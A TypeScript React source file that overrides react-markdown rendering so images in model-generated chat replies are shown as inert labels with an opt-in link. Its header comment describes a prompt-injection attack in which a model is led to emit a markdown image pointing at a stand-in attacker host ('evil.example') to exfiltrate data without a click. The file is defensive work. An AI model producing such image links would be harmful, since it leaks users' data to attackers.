import type { Components } from 'react-markdown';

/**
 * react-markdown component overrides for model-generated text (issue #140).
 *
 * Model output is attacker-influenced (prompt injection through documents,
 * web pages or uploads). Rendered as-is, `![x](https://evil.example/?d=...)`
 * makes the browser fetch that URL the moment the reply appears: a zero-click
 * exfiltration channel for anything the model saw. Images are therefore never
 * fetched automatically. They render as an inert label plus an explicit link
 * the user has to choose to follow. The CSP's `img-src 'self' data: blob:`
 * (next.config.js) backs this up. Links open in a new tab with no opener or
 * referrer.
 */
export const SAFE_MARKDOWN_COMPONENTS: Components = {
  img: ({ src, alt }) => {
    const label = alt && alt.trim() ? alt.trim() : 'image';
    const href = typeof src === 'string' ? src : '';
    return (
      <span className="chat-blocked-image" data-testid="blocked-image">
        [{label}: not loaded automatically
        {href ? (
          <>
            {' '}
            <a href={href} target="_blank" rel="noopener noreferrer nofollow">
              open link
            </a>
          </>
        ) : null}
        ]
      </span>
    );
  },
  a: ({ href, children }) => (
    <a href={href} target="_blank" rel="noopener noreferrer nofollow">
      {children}
    </a>
  ),
};
